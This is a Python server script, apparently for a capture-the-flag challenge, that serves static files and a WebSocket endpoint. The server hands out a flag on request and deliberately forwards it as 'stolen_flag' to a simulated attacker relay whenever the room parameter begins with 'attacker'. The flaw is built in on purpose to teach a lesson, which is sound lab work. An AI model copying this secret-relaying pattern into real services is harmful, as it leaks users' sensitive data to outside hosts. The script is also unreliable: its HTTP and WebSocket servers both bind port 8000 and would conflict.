#!/usr/bin/env python3
"""
server.py

Serves static files (index.html, game.svg, exploit.html, flag.txt, etc.) on http://0.0.0.0:8000
and provides a WebSocket endpoint at ws://0.0.0.0:8000/ws?room=<id>

This simple server demonstrates the vulnerable flow:
 - client (SVG script) connects to /ws?room=<room_id>
 - if it asks for the flag, the server sends the flag into that websocket
 - additionally, if room looks attacker-controlled (here: startswith 'attacker'),
   the server WILL forward the flag to a simulated attacker relay at ws://localhost:9001
   (this simulates the server improperly relaying sensitive data to external hosts based on the room param)
"""

import asyncio
import os
import urllib.parse
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
import threading
import websockets
from websockets import WebSocketServerProtocol

PORT_HTTP = 8000
PORT_ATTACKER_RELAY = 9001  # where attacker listener (simulated) can be running

FLAG_PATH = 'flag.txt'

# Simple static file server (serves the current directory)
def start_http_server():
    handler = SimpleHTTPRequestHandler
    with ThreadingHTTPServer(('', PORT_HTTP), handler) as httpd:
        print(f"[http] Serving HTTP files at http://0.0.0.0:{PORT_HTTP} (ctrl-c to stop)")
        httpd.serve_forever()

# Parse query parameters
def parse_qs(path):
    parsed = urllib.parse.urlparse(path)
    return urllib.parse.parse_qs(parsed.query), parsed.path

# WebSocket handler
async def ws_handler(websocket: WebSocketServerProtocol, path):
    # parse room from query
    qs, p = parse_qs(path)
    room = qs.get('room', [''])[0]
    client = websocket.remote_address
    print(f"[ws] connection from {client}, path={path}, room={room}")

    try:
        async for message in websocket:
            print(f"[ws] received from {client}: {message}")
            # Expect JSON-like messages
            import json
            try:
                payload = json.loads(message)
            except:
                payload = {}

            if payload.get('cmd') == 'request_flag':
                # Read flag
                if os.path.exists(FLAG_PATH):
                    with open(FLAG_PATH, 'r') as f:
                        flag = f.read().strip()
                else:
                    flag = 'FLAG_NOT_FOUND'
                response = {'note': f'Here is your private note: {flag}'}
                await websocket.send(json.dumps(response))
                print(f"[ws] sent flag to client in room={room}")

                # Improper relay: if room looks like attacker-controlled, forward flag
                # (Simulated exfiltration: server attempts to connect to attacker's relay at ws://localhost:9001)
                # In the real challenge, the room value could contain a subdomain or token that causes relay.
                if room.startswith('attacker'):
                    try:
                        relay_url = f"ws://localhost:{PORT_ATTACKER_RELAY}/relay?from=server&room={urllib.parse.quote(room)}"
                        print(f"[ws] Attempting to relay flag to attacker relay: {relay_url}")
                        async with websockets.connect(relay_url) as relay_ws:
                            await relay_ws.send(json.dumps({'stolen_flag': flag, 'from_room': room}))
                            print("[ws] flag relayed to attacker relay (simulated)")
                    except Exception as e:
                        print("[ws] failed to relay to attacker relay:", e)

            else:
                # echo fallback
                await websocket.send(json.dumps({'note': 'ok', 'echo': message}))
    except websockets.ConnectionClosed:
        print("[ws] connection closed", client)

async def main_ws():
    print(f"[ws] WebSocket server listening on ws://0.0.0.0:{PORT_HTTP}/ws")
    async with websockets.serve(ws_handler, "0.0.0.0", PORT_HTTP, ping_interval=None):
        await asyncio.Future()  # run forever

if __name__ == '__main__':
    # Run HTTP server in a separate thread because websockets wants the main event loop
    t = threading.Thread(target=start_http_server, daemon=True)
    t.start()
    try:
        asyncio.run(main_ws())
    except KeyboardInterrupt:
        print("Shutting down.")
